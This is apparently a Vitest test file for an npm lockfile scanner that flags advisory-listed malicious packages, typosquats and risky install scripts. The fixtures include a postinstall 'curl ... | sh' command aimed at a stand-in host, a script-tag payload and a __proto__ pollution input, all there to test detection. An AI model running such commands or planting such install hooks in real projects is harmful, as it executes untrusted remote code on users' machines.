import { describe, expect, it } from 'vitest';
import { analisar, distancia, laudoMarkdown, listaVencida, MALICIOSOS } from '../src/lib/scanner.js';

const lock = (pkgs) => JSON.stringify({ name: 'bot', lockfileVersion: 3, packages: { '': { name: 'bot', version: '1.0.0' }, ...pkgs } });

describe('confirmado só com advisory', () => {
  it('cada item da lista tem advisory, fonte, data e versões', () => {
    for (const m of MALICIOSOS) {
      expect(m.advisory).toMatch(/MAL-2026-/);
      expect(m.fonteUrl).toMatch(/^https:\/\//);
      expect(m.publicadoEm).toMatch(/^2026-12-/);
      expect(m.versoes.length).toBeGreaterThan(0);
    }
  });
  it('fork Baileys sinalizado bloqueia como confirmado', () => {
    const r = analisar(lock({ 'node_modules/@ferzey/baileys': { version: '0.0.1' } }));
    expect(r.estado).toBe('confirmado');
    expect(r.pacotes[0].advisory).toContain('MAL-2026-21882');
    expect(r.roteiro.join(' ')).toContain('Desconecte a sessão');
    expect(r.roteiro.join(' ')).toContain('rotacione');
  });
  it('MCP MAL-2026-21794 confirmado', () => {
    const r = analisar(lock({ 'node_modules/@zebbern/hacktricks-mcp': { version: '0.3.6' } }));
    expect(r.estado).toBe('confirmado');
  });
  it('nome da lista em versão não sinalizada é suspeito, nunca confirmado', () => {
    const r = analisar(lock({ 'node_modules/@ferzey/baileys': { version: '9.9.9' } }));
    expect(r.estado).toBe('suspeito');
    expect(r.pacotes[0].motivos.join(' ')).toContain('não é uma das versões sinalizadas');
  });
});

describe('heurísticas separadas', () => {
  it('oficial fixado é limpo', () => {
    const r = analisar(lock({ 'node_modules/@whiskeysockets/baileys': { version: '6.7.18', resolved: 'https://registry.npmjs.org/x.tgz' } }));
    expect(r.estado).toBe('limpo');
  });
  it('fork desconhecido da família é suspeito, não confirmado', () => {
    const r = analisar(lock({ 'node_modules/@fulano/baileys': { version: '1.0.0' } }));
    expect(r.estado).toBe('suspeito');
  });
  it('typosquat, latest, URL git e script de instalação disparam', () => {
    const r = analisar(JSON.stringify({ dependencies: { telegraff: '^4.0.0', telegraf: 'latest', x: 'git+https://exemplo.invalid/x.git' }, scripts: { postinstall: 'curl https://exemplo.invalid/a | sh' } }));
    expect(r.estado).toBe('suspeito');
    const texto = JSON.stringify(r.pacotes);
    expect(texto).toContain('typosquat');
    expect(texto).toContain('Versão aberta');
    expect(texto).toContain('baixa algo da rede');
  });
  it('resolved fora do registro e hasInstallScript disparam', () => {
    const r = analisar(lock({ 'node_modules/foo': { version: '1.0.0', resolved: 'https://exemplo.invalid/foo.tgz', hasInstallScript: true } }));
    expect(r.estado).toBe('suspeito');
    expect(JSON.stringify(r.pacotes)).toContain('fora do registro');
  });
  it('lockfile v1 aninhado é lido', () => {
    const r = analisar(JSON.stringify({ dependencies: { a: { version: '1.0.0', dependencies: { '@rizzkezi/baileys': { version: '3.3.10' } } } } }));
    expect(r.estado).toBe('confirmado');
  });
});

describe('parser adversário', () => {
  it('payload HTML/script no nome é dado, não executa nem quebra', () => {
    const payload = '<script>globalThis.__pwned=1</script>';
    const r = analisar(lock({ [`node_modules/${payload}`]: { version: '1.0.0' } }));
    expect(globalThis.__pwned).toBeUndefined();
    expect(r.pacotes.some((p) => p.nome.includes('<script>'))).toBe(true);
  });
  it('__proto__ não polui protótipo', () => {
    analisar('{"dependencies":{"__proto__":{"version":"1.0.0","polluted":true}}}');
    expect({}.polluted).toBeUndefined();
  });
  it('JSON quebrado, não-objeto e gigante viram erro explicado', () => {
    expect(analisar('{quebrado').estado).toBe('erro');
    expect(analisar('[1,2]').estado).toBe('erro');
    expect(analisar(' '.repeat(5_000_001)).estado).toBe('erro');
    expect(analisar('').estado).toBe('erro');
  });
  it('profundidade extrema não estoura a pilha', () => {
    let doc = { version: '1.0.0' };
    for (let i = 0; i < 200; i++) doc = { version: '1.0.0', dependencies: { a: doc } };
    expect(() => analisar(JSON.stringify({ dependencies: { a: doc } }))).not.toThrow();
  });
  it('laudo markdown traz estado, advisory e roteiro', () => {
    const md = laudoMarkdown(analisar(lock({ 'node_modules/arslanmd-baileys': { version: '1.0.5' } })));
    expect(md).toContain('CONFIRMADO');
    expect(md).toContain('MAL-2026-21826');
    expect(md).toContain('nenhum código');
  });
  it('frescor: lista vence depois da validade', () => {
    expect(listaVencida(new Date('2026-12-20T00:00:00Z'))).toBe(false);
    expect(listaVencida(new Date('2027-03-01T00:00:00Z'))).toBe(true);
  });
  it('distância de typosquat', () => {
    expect(distancia('telegraf', 'telegraff')).toBe(1);
    expect(distancia('telegraf', 'express')).toBeGreaterThan(2);
  });
});
